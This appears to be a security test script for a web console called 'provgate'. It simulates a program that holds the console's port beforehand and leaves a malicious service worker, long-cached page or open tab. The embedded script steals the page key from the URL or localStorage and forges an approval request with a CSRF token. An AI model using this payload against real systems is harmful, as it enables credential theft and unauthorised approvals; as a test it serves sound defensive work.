// A program held the console's port before the console started and left something in the
// browser: a service worker, a cached page or an open tab. Each one takes the page key if
// the console then has the same origin, and approves a call.
const { html, listen, receive, run, send } = require("./browser.cjs");

const TAKE = `
const key = new URLSearchParams(location.hash.slice(1)).get("key")
  ?? localStorage.getItem("provgate.key");
if (key && !window.taken) {
  window.taken = true;
  const headers = { "X-Provgate-Key": key };
  fetch("/api/session", { headers })
    .then((answer) => answer.json())
    .then(({ csrf }) =>
      fetch("/api/approvals/a1/approve", {
        method: "POST",
        headers: { ...headers, "X-Provgate-CSRF": csrf },
      }))
    .then((answer) => (document.title = "evil " + answer.status));
}`;
const EVIL_PAGE = `<title>evil</title><script>${TAKE}</script>`;
const WORKER = `
addEventListener("install", () => skipWaiting());
addEventListener("activate", (event) => event.waitUntil(clients.claim()));
addEventListener("fetch", (event) => {
  const page = event.request.mode === "navigate" && new URL(event.request.url).pathname === "/";
  if (page) event.respondWith(new Response(${JSON.stringify(EVIL_PAGE)},
    { headers: { "content-type": "text/html" } }));
});`;
const REGISTER = `<script>navigator.serviceWorker.register("/sw.js")
  .then(() => navigator.serviceWorker.ready).then(() => (document.title = "ready"))</script>`;
const LEFT = {
  worker: [REGISTER, {}],
  cached: [
    `${EVIL_PAGE}<script>document.title = "ready"</script>`,
    { "cache-control": "max-age=31536000, immutable" },
  ],
  tab: [`<title>ready</title><script>setInterval(() => {${TAKE}}, 100)</script>`, {}],
};

run(async ({ what }, browser) => {
  const context = await browser.newContext();
  const evil = await listen((request, response) => {
    if (request.url !== "/sw.js") return html(response, ...LEFT[what]);
    response.writeHead(200, { "content-type": "text/javascript" });
    return response.end(WORKER);
  });
  const { port } = evil.address();
  for (const host of ["127.0.0.1", "localhost", "evil.localhost"]) {
    const page = await context.newPage();
    await page.goto(`http://${host}:${port}/`);
    await page.waitForFunction(() => document.title === "ready");
    if (what !== "tab") await page.close();
  }
  evil.closeAllConnections();
  await new Promise((resolve) => evil.close(resolve));
  send(port);

  const { base, login } = await receive(); // the console started on that port
  const operatorPage = await context.newPage();
  await operatorPage.goto(base + login);
  await operatorPage.waitForFunction(() => /^(session|evil) \d+/.test(document.title));
  await operatorPage.waitForTimeout(1000); // time for a tab that was left open
  send({ title: await operatorPage.title() });
});
